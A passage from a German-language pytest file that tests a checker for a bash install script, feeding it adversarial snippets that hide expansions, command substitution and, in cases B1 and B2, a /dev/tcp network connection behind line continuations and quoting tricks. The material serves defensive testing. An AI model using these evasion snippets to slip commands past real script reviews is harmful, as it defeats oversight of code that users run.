def test_harmlose_formen_bleiben_in_der_klasse_gruen(zeile):
    assert arithmetik_befunde(lies_shell(_echt() + "\n" + zeile + "\n")) == []


# =========================================================================== A1233 Runde 2: Lesung wie bash
#
# G-A1233 R1: eine Zeilenfortsetzung zwischen ``$`` und Klammer (``$\<NL>{v:$d}``) versteckte jede Erweiterung
# vor dem Lexer; 12 Angriffe kamen bei grüner Probe durch. Entscheid der Steuerung: die Probe baut bash nicht
# mehr allein nach, sondern liest das Skript so, wie bash selbst es versteht. ``erlaubnis_befunde`` ist rot,
# wenn eine der drei Lesungen rot ist: (1) Rohtext, dazu Zeilenfortsetzung nur am Wortende nach Leerraum;
# (2) kanonische Form ``bash --pretty-print`` (bash 5.2 oder neuer; fehlt sie unter Linux: rot, auf macOS
# übersprungen); (3) Gleichheit: der Lexer findet auf beiden Formen dieselben Erweiterungen und Befehle.

FS = "\\\n"   # Zeilenfortsetzung: Rückstrich und Zeilenumbruch

#: Die 12 Angriffe der Gegenlesung G-A1233 R1 (anhang/20261219-G-A1233/angriffe_g.py), wörtlich: Vorlauf, Zeile.
FORTSETZUNG_G = {
    "G01-teilwort-angefuehrt": ('d="$1"; v=x', f'echo "${FS}{{v:$d}}"'),
    "G02-teilwort-ohne-anfuehrung": ('d="$1"; v=x', f'echo ${FS}{{v:$d}}'),
    "G03-teilwort-laenge": ('d="$1"; v=x', f'echo "${FS}{{v:0:$d}}"'),
    "G04-arithmetik": ('d="$1"; v=x', f'echo "${FS}((d))"'),
    "G05-arithmetik-alt": ('d="$1"; v=x', f'echo "${FS}[d]"'),
    "G06-feldindex": ('d="$1"; v=x; ordner=(x)', f'echo "${FS}{{ordner[d]}}"'),
    "G07-indirekt": ('d="$1"; v=x', f'echo "${FS}{{!d}}"'),
    "G08-prompt": ('d="$1"', f'echo "${FS}{{d@P}}"'),
    "G09-befehlsersetzung": ('', f'echo "${FS}(touch "$HOME/marke")"'),
    "G10-zuweisung": ('d="$1"; v=x', f'v="${FS}{{v:$d}}"'),
    "G11-case-wort": ('d="$1"; v=x', f'case "${FS}{{v:$d}}" in x) ;; esac'),
    "G12-test-n": ('d="$1"; v=x', f'[ -n "${FS}{{v:$d}}" ] || true'),
}
FORTSETZUNG_G_FAELLE = [
    pytest.param(_einsetzen(ort, (vor + "\n" if vor else "") + zeile), id=f"{name}@{k}")
    for name, (vor, zeile) in FORTSETZUNG_G.items() for k, ort in (("oben", "@oben@{S}"), ("angehaengt", "{S}"))
]


def _mit_fortsetzung(stueck: str) -> str:
    """Eine Zeilenfortsetzung an die verletzlichste Stelle: hinter das erste ``$``, sonst hinter das erste Zeichen."""
    i = stueck.find("$")
    i = i + 1 if i >= 0 else 1
    return stueck[:i] + FS + stueck[i:]


#: Je ein Fall mit Zeilenfortsetzung an jedem Ort der Klasse: alle Ausdrücke an allen Orten, alle Befehle an
#: allen Befehlsorten (Matrix aus A1233 R1, jede Stelle mit ``\<NL>`` geteilt).
FORTSETZUNG_KLASSE = (
    [pytest.param(_einsetzen(o, _mit_fortsetzung(x)), id=f"fs-{n}@{k}")
     for n, x in ARITH_AUSDRUECKE.items() for k, o in ARITH_ORTE.items()]
    + [pytest.param(_einsetzen(o, _mit_fortsetzung(s)), id=f"fs-{n}@{k}")
       for n, s in ARITH_BEFEHLE.items() for k, o in BEFEHL_ORTE.items()]
)

#: Drei eigene Verstecke, die den Lexer und bash auseinanderbringen (A1233 R2), je mit Variante. Wert und
#: bash-Beleg in ``test_a1229_bausteine_erlaubnis.py`` (``VERSTECKE_R2``).
VERSTECKE = {
    # 1 · Anführung in einer ungequoteten Erweiterung: bash nimmt ``'}'`` bzw. ``$'}'`` als ein Zeichen, der
    #     alte Lexer endet am ersten ``}`` und hält den Rest bis zum ``'`` im Kommentar für Anführung.
    "ansi-c-in-erweiterung": "echo ${v:-$'}'} ${v:$d} #'",
    "anfuehrung-in-erweiterung": "echo ${v:-'}'} ${v:$d} #'",
    # 2 · Rückstrich in einem Namen: im Endwort eines Here-Dokuments (bash fügt E und X zu einem
    #     ungequoteten EX zusammen, der Lexer hielt es für gequotet) und im Befehlsnamen.
    "rueckstrich-im-endwort": f"cat <<E{FS}X\n${{v:$d}}\nEX",
    "rueckstrich-im-befehlsnamen": "l\\et d || true",
    "rueckstrich-im-schalter": "declare -\\i z; z=$d",
    # 3 · Here-Dokument: ohne Anführung des Endworts wertet bash den Körper aus (der alte Lexer las ihn nur
    #     bis zum ersten ``\"``); mit Anführung ist er Text.
    "heredoc-ohne-anfuehrung": 'cat <<E\n\\" ${v:$d}\nE',
    "heredoc-fortsetzung-im-koerper": f"cat <<E\n${FS}{{v:$d}}\nE",
    "heredoc-mit-anfuehrung": "cat <<'E'\n${v:$d}\nE",
}


def _lesungen(text: str):
    """Die drei Lesungen einzeln: (Rohtext, Fortsetzung, kanonisch, Gleichheit)."""
    from test_a1178_linux_paket import ERLAUBNIS
    kanon = bash_kanonisch(text)
    return (_erlaubnis_einzeln(text, ERLAUBNIS), fortsetzung_befunde(text),
            _erlaubnis_einzeln(kanon, ERLAUBNIS), gleichheit_befunde(text, kanon))


def test_r2_die_kanonische_form_ist_die_von_bash():
    """bash löst Fortsetzung, ``$'…'`` und gequotete Endwörter selbst auf (nachgemessen 19.12.)."""
    kanon = bash_kanonisch(f'echo "${FS}{{a}}"\nx=$\'\\x24{{b}}\'\ncat <<E{FS}X\n$c\nEX\n')
    assert 'echo "${a}"' in kanon and "x='${b}'" in kanon and "cat <<EX\n" in kanon, kanon


def test_r2_das_echte_skript_ist_in_jeder_lesung_gruen():
    roh, fs, kanon, gleich = _lesungen(_echt())
    assert (roh, fs, kanon, gleich) == ([], [], [], [])


@pytest.mark.parametrize("text", FORTSETZUNG_G_FAELLE)
def test_r2_die_12_angriffe_der_gegenlesung_sind_in_jeder_lesung_rot(text):
    """Jeder Angriff der Gegenlesung ist rot, und zwar in jeder der drei neuen Lesungen einzeln (eine
    abgeschaltete Lesung fällt darum auf): Fortsetzung, kanonische Form, Gleichheit."""
    from test_a1178_linux_paket import ERLAUBNIS
    roh, fs, kanon, gleich = _lesungen(text)
    assert _probe(text)
    assert fs, "Rohtext: Zeilenfortsetzung nicht erkannt"
    assert set(kanon) - set(roh), "kanonische Lesung sieht nichts, was der Rohtext nicht sieht"
    assert gleich, "Gleichheitsprobe lässt die Abweichung durch"
    gesamt = erlaubnis_befunde(text, ERLAUBNIS)
    assert any(b.startswith("kanonisch: ") for b in gesamt) and any(b.startswith("Gleichheit") for b in gesamt)
    assert any(b.startswith("Zeilenfortsetzung") for b in gesamt)


@pytest.mark.parametrize("text", FORTSETZUNG_KLASSE)
def test_r2_jede_stelle_der_klasse_mit_fortsetzung_ist_rot(text):
    """``$\\<NL>`` an jedem Ort der Klasse: die Probe ist rot, die Fortsetzung allein ist rot, und die
    kanonische Lesung allein findet die Rechnung (Klasse auf der Form von bash)."""
    assert _probe(text)
    assert fortsetzung_befunde(text)
    assert arithmetik_befunde(lies_shell(bash_kanonisch(text))), "Klasse auf der kanonischen Form grün"


@pytest.mark.parametrize("name", sorted(VERSTECKE))
def test_r2_die_eigenen_verstecke_sind_rot(name):
    text = _einsetzen("{S}", VERSTECKE[name])
    assert _probe(text), name


#: Die Verstecke, die den Lexer der Runde 1 und bash auseinanderbringen: hier sehen Rohtext und kanonische
#: Form nicht dasselbe (Gleichheit rot) oder die kanonische Form ist für den Lexer nicht lesbar (rot).
@pytest.mark.parametrize("name", ["ansi-c-in-erweiterung", "anfuehrung-in-erweiterung", "rueckstrich-im-endwort",
                                  "heredoc-fortsetzung-im-koerper"])
def test_r2_verstecke_bringen_rohtext_und_bash_auseinander(name):
    from test_a1178_linux_paket import ERLAUBNIS
    gesamt = erlaubnis_befunde(_einsetzen("{S}", VERSTECKE[name]), ERLAUBNIS)
    assert any(b.startswith(("Gleichheit", "kanonisch: Skript nicht")) for b in gesamt), gesamt


@pytest.mark.parametrize("name", ["heredoc-ohne-anfuehrung", "heredoc-fortsetzung-im-koerper",
                                  "rueckstrich-im-endwort", "rueckstrich-im-befehlsnamen",
                                  "rueckstrich-im-schalter"])
def test_r2_die_klasse_sieht_die_rechnung_im_versteck(name):
    """Der Lexer selbst liest den Körper eines ungequoteten Here-Dokuments jetzt wie bash (ganz, ``\\"`` als
    zwei Zeichen); die Klasse findet die Rechnung auf der kanonischen Form."""
    text = _einsetzen("{S}", VERSTECKE[name])
    assert arithmetik_befunde(lies_shell(bash_kanonisch(text))), name


def test_r2_heredoc_koerper_wird_ganz_gelesen():
    lesung = lies_shell('cat <<E\n\\" ${v:$d}\nE\n')
    assert "${v:$d}" in lesung.ausdruecke
    assert arithmetik_befunde(lesung)


@pytest.mark.parametrize("zeile, rot", [
    pytest.param(f"echo a {FS}  b", False, id="nach-leerraum"),
    pytest.param(f"echo a\t{FS}b", False, id="nach-tab"),
    pytest.param(f"echo a{FS}b", True, id="mitten-im-wort"),
    pytest.param(f'echo "${FS}{{v}}"', True, id="nach-dollar"),
    pytest.param(f"echo a \\\\{FS}b", True, id="nach-rueckstrich"),
    pytest.param("echo a \\\\\nb", False, id="gerade-rueckstriche-sind-text"),
    pytest.param(f"echo $'a{FS}b'", True, id="in-ansi-c-fail-closed"),
])
def test_r2_fortsetzung_nur_am_wortende_nach_leerraum(zeile, rot):
    assert bool(fortsetzung_befunde(zeile + "\n")) is rot


def test_r2_gleichheit_vergleicht_erweiterungen_und_befehle():
    assert gleichheit_befunde('echo "${a}"\n', bash_kanonisch('echo "${a}"\n')) == []
    assert gleichheit_befunde(f'echo "${FS}{{a}}"\n', 'echo "${a}"\n')
    assert gleichheit_befunde("echo a\n", "echo a\nid\n")
    assert gleichheit_befunde("echo a\n", "echo a\necho a\n"), "die Anzahl zählt (ein versteckter zweiter Befehl)"


def test_r2_ohne_bash_ist_die_probe_rot(monkeypatch):
    """Fehlt bash (oder --pretty-print) unter Linux, ist die Probe rot (geschlossen), nie still grün."""
    from test_a1178_linux_paket import ERLAUBNIS
    monkeypatch.setattr(sys.modules[__name__], "KANON_BASH", "/gibt/es/nicht/bash")
    monkeypatch.setattr(sys, "platform", "linux")
    try:
        befunde = erlaubnis_befunde(_echt(), ERLAUBNIS)
    except pytest.skip.Exception:
        pytest.fail("unter Linux darf die fehlende kanonische Lesung nie überspringen, nur rot sein")
    assert befunde and befunde[-1].startswith("kanonische Lesung"), befunde


def test_r2_bash_ohne_pretty_print_ist_rot(monkeypatch, tmp_path):
    from test_a1178_linux_paket import ERLAUBNIS
    alt = tmp_path / "bash"
    alt.write_text("#!/bin/sh\necho 'bash: --pretty-print: invalid option' >&2\nexit 2\n")
    alt.chmod(0o755)
    monkeypatch.setattr(sys.modules[__name__], "KANON_BASH", str(alt))
    monkeypatch.setattr(sys, "platform", "linux")
    assert erlaubnis_befunde(_echt(), ERLAUBNIS)[-1].startswith("kanonische Lesung")


def test_r2_auf_macos_ohne_pretty_print_wird_uebersprungen(monkeypatch):
    monkeypatch.setattr(sys.modules[__name__], "KANON_BASH", "/gibt/es/nicht/bash")
    monkeypatch.setattr(sys, "platform", "darwin")
    with pytest.raises(pytest.skip.Exception, match="macOS"):
        bash_kanonisch("echo a\n")


def test_r2_die_kanonische_lesung_fuehrt_nichts_aus(tmp_path):
    marke = tmp_path / "marke"
    bash_kanonisch(f'touch "{marke}"\necho "$(touch "{marke}")"\n')
    assert not marke.exists()


def test_r2_bash_aelter_als_5_2_ist_rot(monkeypatch, tmp_path):
    """Eine bash, die sich als 5.1 meldet, gilt nicht als kanonische Lesung, auch wenn sie Text ausgibt."""
    from test_a1178_linux_paket import ERLAUBNIS
    alt = tmp_path / "bash"
    alt.write_text('#!/bin/sh\nfor a; do last="$a"; done\n'
                   'case " $* " in *" -c "*) printf "5 1" ;; *) cat "$last" ;; esac\n')
    alt.chmod(0o755)
    monkeypatch.setattr(sys.modules[__name__], "KANON_BASH", str(alt))
    monkeypatch.setattr(sys, "platform", "linux")
    befunde = erlaubnis_befunde(_echt(), ERLAUBNIS)
    assert befunde and befunde[-1].startswith("kanonische Lesung") and "5.1" in befunde[-1], befunde


def test_r2_was_bash_nicht_lesen_kann_ist_rot():
    """Ein Syntaxfehler für bash (der eigene Lexer kennt if/fi nicht) macht die kanonische Lesung rot."""
    from test_a1178_linux_paket import ERLAUBNIS
    befunde = erlaubnis_befunde(_echt() + "\nif true; then\n", ERLAUBNIS)
    assert any(b.startswith("kanonische Lesung: bash --pretty-print endet mit") for b in befunde), befunde


def test_r2_ein_nicht_ganz_gelesener_heredoc_koerper_ist_rot(monkeypatch):
    """Netz unter der Umformung: läse der Lexer den Körper wieder nur bis zum ersten Wort (Umformung von
    Runde 1), ist die Lesung unlesbar und damit rot, nie still kürzer."""
    monkeypatch.setattr(sys.modules[__name__], "_heredoc_als_dq", lambda k: k.replace('"', '\\"'))
    with pytest.raises(Unlesbar, match="nicht ganz lesbar"):
        lies_shell('cat <<E\n\\" ${v:$d}\nE\n')


def test_r2_ein_nicht_kodierbares_zeichen_ist_rot_und_kein_absturz():
    """Gegenprobe R2 (kaputte Eingabe): ein Surrogat im Text ist ein roter Befund, keine Ausnahme."""
    from test_a1178_linux_paket import ERLAUBNIS
    befunde = erlaubnis_befunde(_echt() + "\necho \udcff\n", ERLAUBNIS)
    assert befunde and befunde[-1].startswith("kanonische Lesung: Skript nicht als UTF-8"), befunde


# --------------------------------------------------------------------------- A1236 · Ebene 3
# Der Lexer bleibt als Frühwarnung und ist fail-closed: jede Anführung (``'``, ``"``, ``$'``, ``$"``)
# innerhalb von ``${…}`` ist rot. bash nimmt dort ``'}'`` als ein Zeichen, der Lexer endete am ersten ``}``
# (G-A1233 R2, Mangel 1). Das echte Skript nutzt keine. Tragend ist nicht dieser Lexer, sondern die
# festgeschriebene Fassung (``tests/test_a1236_skript_fassung.py``).
_G2_RUECK = "\\'"   # Rückstrich und ': für bash ein Buchstabe, für den alten Lexer das Ende der Anführung
_G2_V = 'd="$1"; v=x'
_G2_ANGRIFFE = [
    ("A01", _G2_V, "echo ${v:-'}'} ${v:$d} " + _G2_RUECK),
    ("A02", _G2_V, "echo ${v:+'}'} ${v:$d} " + _G2_RUECK),
    ("A03", _G2_V, "echo ${v#'}'} ${v:$d} " + _G2_RUECK),
    ("A04", _G2_V, "echo ${v%'}'} ${v:$d} " + _G2_RUECK),
    ("A05", _G2_V, "echo ${v/'}'/x} ${v:$d} " + _G2_RUECK),
    ("A06", _G2_V, "v=${v:-'}'}${v:$d}" + _G2_RUECK),
    ("A07", _G2_V, "[ -n ${v:-'}'}${v:$d}" + _G2_RUECK + " ] || true"),
    ("A08", _G2_V, "case ${v:-'}'}${v:$d}" + _G2_RUECK + " in *) ;; esac"),
    ("A09", _G2_V, "echo ${v:-'}'} $((d)) " + _G2_RUECK),
    ("A10", _G2_V, "echo ${v:-'}'} $[d] " + _G2_RUECK),
    ("A11", _G2_V + "; ordner=(x)", "echo ${v:-'}'} ${ordner[d]} " + _G2_RUECK),
    ("A12", _G2_V, "echo ${v:-'}'}\n((d)) || true\n: " + _G2_RUECK),
    ("A13", _G2_V, "echo ${v:-'}'}\nlet d || true\n: " + _G2_RUECK),
    ("A14", _G2_V, "echo ${v:-'}'}\ndeclare -i w=d\n: " + _G2_RUECK),
    ("A15", _G2_V, "echo ${v:-'}'}\n[[ $d -eq 1 ]] || true\n: " + _G2_RUECK),
    ("A16", _G2_V, "echo ${v:-'}'} ${#v[d]} " + _G2_RUECK),
    ("A17", "", "echo ${v:-'}'} $(touch \"$HOME/marke\") " + _G2_RUECK),
    ("A18", "", "echo ${v:-'}'}\ntouch \"$HOME/marke\"\n: " + _G2_RUECK),
    ("A19", _G2_V, "echo ${v:-'}'}\"${v:$d}\"" + _G2_RUECK),
    # B1: die Kette aus G-A1229 R2 (Netz über /dev/tcp) hinter ``'}'``; B2: eine versteckte Befehlszeile mit Netz.
    ("B1", "", "v='v[$(exec 3<>/dev/t'\nd='cp/127.0.0.1/9)]'\nd=\"$v$d\"\nv=x\necho ${v:-'}'} ${v:$d} " + _G2_RUECK),
    ("B2", "", "v=x\necho ${v:-'}'}\nexec 3<> \"/dev/t\"\"cp/127.0.0.1/9\"\n: " + _G2_RUECK),
]
#: name -> (Text vor der Zeile, Zeile); wird von ``tests/test_a1236_skript_fassung.py`` wieder verwendet.
ANGRIFFE_G2 = {name: (vor, zeile) for name, vor, zeile in _G2_ANGRIFFE}


def angriff_text(name: str, skript: str | None = None) -> str:
    """Das Skript mit dem Angriff ``name`` hinter ``set -euo pipefail`` (wie die Gegenlesung ihn einsetzte)."""
    vor, zeile = ANGRIFFE_G2[name]
    anker = "set -euo pipefail\n"
    stueck = (vor + "\n" if vor else "") + zeile + "\n"
    return (_echt() if skript is None else skript).replace(anker, anker + stueck, 1)


def test_a1236_das_echte_skript_hat_keine_anfuehrung_in_einer_erweiterung():
    """Messung der Steuerung (``grep`` leer), als Probe festgehalten: der Lexer liest das echte Skript ohne
    den neuen Befund, und keine Erweiterung ``${…}`` im Skript enthält ``'`` oder ``"``."""
    text = _echt()
    assert not any("Anführung in ${" in b for b in _probe(text))
    j = 0
    while (i := text.find("${", j)) >= 0:
        j = i + 2
        ende = text.find("}", j)
        assert ende > 0
        assert not set(text[i:ende]) & {"'", '"'}, text[i:ende]


@pytest.mark.parametrize("name", sorted(ANGRIFFE_G2))
def test_a1236_jeder_angriff_der_gegenlesung_ist_am_lexer_rot(name):
    """A01 bis A19, B1 und B2 (G-A1233 R2): rot, und zwar wegen der Anführung in ``${…}`` (auch A02, das
    schon wegen ``:+`` rot war: der Grund wird mitgeprüft, damit ein Rückfall auffällt)."""
    befunde = _probe(angriff_text(name))
    assert any("Anführung in ${" in b for b in befunde), (name, befunde)


@pytest.mark.parametrize("zeile", [
    "echo ${v:-'x'}",
    'echo ${v:-"x"}',
    'echo "${v:-"x"}"',
    "echo ${v:-$'x'}",
    'echo ${v:-$"x"}',
    "echo ${v/'a'/b}",
    "echo ${v#'}'}",
    "echo $(echo ${v:-'}'})",
    "x=$(echo \"${v:-'}'}\")",
], ids=lambda z: z[:40])
def test_a1236_jede_anfuehrung_in_einer_erweiterung_ist_rot(zeile):
    """Fail-closed: ``'``, ``"``, ``$'``, ``$"`` innerhalb von ``${…}`` an jedem Ort sind rot, auch dort, wo
    bash die Anführung als Text liest (``"${v:-'}'}"``)."""
    assert any("Anführung in ${" in b for b in _probe(_einsetzen("{S}", zeile))), zeile


@pytest.mark.parametrize("zeile", [
    "echo '${v:$d}'",           # einfache Anführung ausserhalb von ${…}: Text, keine Erweiterung
    'echo "a ${v:-b} c"',       # doppelte Anführung um die Erweiterung, nicht in ihr
    "echo ${v:-\\'}",           # maskiertes Zeichen: kein Anführungszeichen
], ids=lambda z: z[:30])
def test_a1236_anfuehrung_ausserhalb_der_erweiterung_loest_den_neuen_befund_nicht_aus(zeile):
    assert not any("Anführung in ${" in b for b in _probe(_einsetzen("{S}", zeile))), zeile


# --------------------------------------------------------------------------- A1241 · N1 aus G-A1234: ``exec`` in vier weiteren Formen

#: Die drei erlaubten Argumentlisten als Text (so, wie das Skript sie schreibt).
_EXEC_ARGUMENTE = {
    "vpy": '"$vpy" -I -m aiimaging.bausteine',
    "ziel": '"$ziel/bin/python" -I -m aiimaging.bausteine',
    "ziel-zeigen": '"$ziel/bin/python" -I -m aiimaging.bausteine --zeigen',
}
#: Die vier Formen aus N1 (G-A1234): das Skript braucht keine von ihnen für seine vier Modulaufrufe. Das echte Skript
#: ruft ``exec`` je allein auf einer Zeile auf, hinter einer Zeile (nie hinter ``then``, ``{`` oder ``;``), vor einem
#: Zeilenumbruch (nie vor ``||``, ``&&``, ``|``, ``;``), und stets innerhalb eines ``if … fi``.
EXEC_FORMEN = {
    "nackt": "exec {A}",
    "oder-true": "exec {A} || true",
    "if-true-then": "if true; then exec {A}; fi",
    "klammer": "{{ exec {A}; }}",
}
EXEC_FORMEN_FAELLE = [pytest.param(f, a, id=f"{fn}@{an}") for fn, f in EXEC_FORMEN.items()
                      for an, a in _EXEC_ARGUMENTE.items()]


@pytest.mark.parametrize("form,argumente", EXEC_FORMEN_FAELLE)
def test_die_vier_formen_aus_n1_sind_je_einzeln_rot(form, argumente):
    zeile = form.format(A=argumente)
    for ort in ("angehaengt", "oben"):
        text = _einsetzen(BEFEHL_ORTE[ort], zeile)
        befunde = _probe(text)
        assert befunde, f"{zeile!r} @ {ort}: kein Fund"
        assert any("exec" in b for b in befunde), (zeile, ort, befunde)


def test_die_vier_echten_modulaufrufe_bleiben_ohne_fund():
    """Zeilen 72, 74, 185, 187 laut G-A1236 (skript-gelesen.md): das echte Skript ist 0 Funde."""
    echt = _echt()
    assert _probe(echt) == []
    assert len(re.findall(r"^\s*exec ", echt, flags=re.M)) == 3   # die drei exec-Zeilen: 72, 74, 185
    assert len(re.findall(r"-m aiimaging\.bausteine", echt)) == 4  # dazu die vierte Zeile (187) ohne exec


def test_ein_exec_in_einem_if_block_ueber_mehrere_zeilen_bleibt_gruen():
    """So schreibt das echte Skript es: ``exec`` allein auf seiner Zeile, im Block, vor einem Zeilenumbruch."""
    text = _einsetzen("{S}", 'if [ "$modus" = "x" ]; then\n  exec "$vpy" -I -m aiimaging.bausteine\nfi')
    assert [b for b in _probe(text) if "exec" in b] == []


@pytest.mark.parametrize("zeile", [
    'exec "$vpy" -I -m aiimaging.bausteine >/dev/null',
    'exec "$vpy" -I -m aiimaging.bausteine | cat',
    'exec "$vpy" -I -m aiimaging.bausteine && true',
    'exec "$vpy" -I -m aiimaging.bausteine &',
    'if exec "$vpy" -I -m aiimaging.bausteine; then true; fi',
    'x=$(exec "$vpy" -I -m aiimaging.bausteine)',
])
def test_weitere_exec_umwege_ausserhalb_des_blocks_sind_rot(zeile):
    assert [b for b in _probe(_einsetzen("{S}", zeile)) if "exec" in b or "Befehl" in b]


@pytest.mark.parametrize("muster", ["if)", "if|x)", "x|if)", "fi)", "fi|x)"])
def test_ein_if_oder_fi_als_case_muster_taeuscht_die_tiefe_nicht_vor(muster):
    """Gegenprobe A1241, Fall 32: ``if)`` links einer ``case``-Zeile ist ein Muster und kein ``if``-Block; ein
    nacktes ``exec`` dahinter bleibt rot (ausserhalb jedes if-Blocks)."""
    text = _einsetzen("{S}", f'case x in\n  {muster} echo x ;;\nesac\nexec "$vpy" -I -m aiimaging.bausteine')
    assert any("ausserhalb jedes if-Blocks" in b for b in _probe(text)), (muster, _probe(text))


@pytest.mark.parametrize("vorher", [
    'if [ -n "$ziel" ]; then echo x; fi | cut -d. -f1',   # M1 aus G-A1241: ``fi`` vor ``|`` ausserhalb von case
    'if [ -n "$ziel" ]; then echo x; fi | cat | cat',
    'if true; then echo x; fi | if true; then cat; fi',
    'if true; then echo x; fi ) | true',
    'f() { if true; then echo x; fi | cut -d. -f1; }',
])
def test_ein_fi_vor_pipe_ausserhalb_von_case_schliesst_den_block_a1241_r2(vorher):
    """A1241 R2, Mangel 2: die Ausnahme für Muster gilt nur innerhalb ``case … esac`` an Musterposition; sonst
    schliesst jedes ``fi`` den Block, und ein nacktes ``exec`` dahinter ist ausserhalb jedes if-Blocks."""
    text = _einsetzen("{S}", f'{vorher}\nexec "$ziel/bin/python" -I -m aiimaging.bausteine')
    assert any("ausserhalb jedes if-Blocks" in b for b in _probe(text)), (vorher, _probe(text))


@pytest.mark.parametrize("ort", ["angehaengt", "oben", "im-if", "nach-und"])
def test_m1_ist_an_jedem_befehlsort_rot_oder_der_ort_ist_ein_if(ort):
    zeile = 'if [ -n "$ziel" ]; then echo x; fi | cut -d. -f1\nexec "$ziel/bin/python" -I -m aiimaging.bausteine'
    befunde = [b for b in _probe(_einsetzen(BEFEHL_ORTE[ort], zeile)) if "exec" in b]
    if ort == "im-if":
        assert befunde == []   # dort steht das ``exec`` wirklich in einem äusseren if-Block
    else:
        assert befunde, ort


def test_ein_case_in_einem_if_block_behaelt_das_exec_im_block():
    """Gegenprobe zu Mangel 2: Muster ``fi)`` und ``if|x)`` in einem case in einem if-Block ändern die Tiefe nicht."""
    text = _einsetzen("{S}", 'if true; then\n  case x in\n    fi) echo a ;;\n    if|x) echo b ;;\n  esac\n'
                              '  exec "$vpy" -I -m aiimaging.bausteine\nfi')
    assert [b for b in _probe(text) if "exec" in b] == []


def test_ein_case_ohne_letztes_doppelsemikolon_schliesst_vor_dem_exec():
    text = _einsetzen("{S}", 'if true; then\n  case x in\n    a) echo a\n  esac\n'
                              '  exec "$vpy" -I -m aiimaging.bausteine\nfi')
    assert [b for b in _probe(text) if "exec" in b] == []
    text = _einsetzen("{S}", 'case x in\n  a) echo a\nesac\nexec "$vpy" -I -m aiimaging.bausteine')
    assert any("ausserhalb jedes if-Blocks" in b for b in _probe(text))
